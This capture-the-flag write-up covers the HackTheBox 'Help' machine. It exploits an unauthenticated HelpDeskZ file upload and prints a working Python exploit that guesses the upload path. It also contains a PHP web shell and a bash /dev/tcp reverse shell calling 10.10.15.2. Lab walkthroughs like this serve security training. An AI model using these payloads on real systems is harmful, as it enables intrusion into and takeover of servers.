---
description: HelpDeskZ exploitation from the Help HackTheBox machine.
icon: briefcase
---

# HelpDeskZ

## HelpDeskZ file upload

The `/support` application on the Help machine uses the HelpDeskZ help desk platform.

<figure><img src="../.gitbook/assets/image (1277).png" alt="HelpDeskZ application"><figcaption></figcaption></figure>

Search for public HelpDeskZ exploits. An arbitrary file upload vulnerability works without authentication.

{% code overflow="wrap" %}
```bash
searchsploit helpdeskz
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (1286).png" alt="Searchsploit results for HelpDeskZ"><figcaption></figcaption></figure>

The exploit calculates the upload path from the file name and upload timestamp.

{% code overflow="wrap" %}
```python
import sys
import requests
import hashlib
from time import time


def md5(data):
    return hashlib.md5(data).hexdigest()


def get(base, filename, at):
    uploaded_file = "{}/uploads/tickets/{}.{}".format(
        base.rstrip("/"), md5(filename + str(at)), filename.split(".")[-1]
    )

    r = requests.get(uploaded_file)
    if r.status_code == 200:
        return uploaded_file


def main(argv):
    if len(sys.argv) < 3:
        print("USAGE: {} HELPDESKZ_URL FILENAME".format(argv[0]))
        return
    for i in range(1000):
        url = get(argv[1], argv[2], int(time() - i))
        if url is not None:
            print(url)
            return
    print("Oops ... not found")


if __name__ == "__main__":
    main(sys.argv)
```
{% endcode %}

Run the exploit against the HelpDeskZ instance.

{% code overflow="wrap" %}
```bash
python2 exploit.py http://help.htb/support/ cmd.php
```
{% endcode %}

Upload a minimal PHP web shell as `cmd.php`.

{% code overflow="wrap" %}
```php
<?php
echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
?>
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (1280).png" alt="HelpDeskZ upload exploit"><figcaption></figcaption></figure>

The exploit returns the uploaded file path.

* [Uploaded web shell](http://help.htb/support/uploads/tickets/570cb591d88c7ef87a44cae4f86e3c4d.php)

Confirm remote command execution.

{% code overflow="wrap" %}
```bash
http://help.htb/support/uploads/tickets/570cb591d88c7ef87a44cae4f86e3c4d.php?cmd=id
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (1285).png" alt="Remote command execution through the web shell"><figcaption></figcaption></figure>

Read the user flag.

{% code overflow="wrap" %}
```bash
?cmd=cat /home/help/user.txt
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (1287).png" alt="User flag through the web shell"><figcaption></figcaption></figure>

Start a listener for a reverse shell.

{% code overflow="wrap" %}
```bash
nc -nvlp 443
```
{% endcode %}

Execute the following command through the web shell.

{% code overflow="wrap" %}
```bash
bash -c "bash -i >%26 /dev/tcp/10.10.15.2/443 0>%261"
```
{% endcode %}

<figure><img src="../.gitbook/assets/image (1289).png" alt="Reverse shell from the Help machine"><figcaption></figcaption></figure>
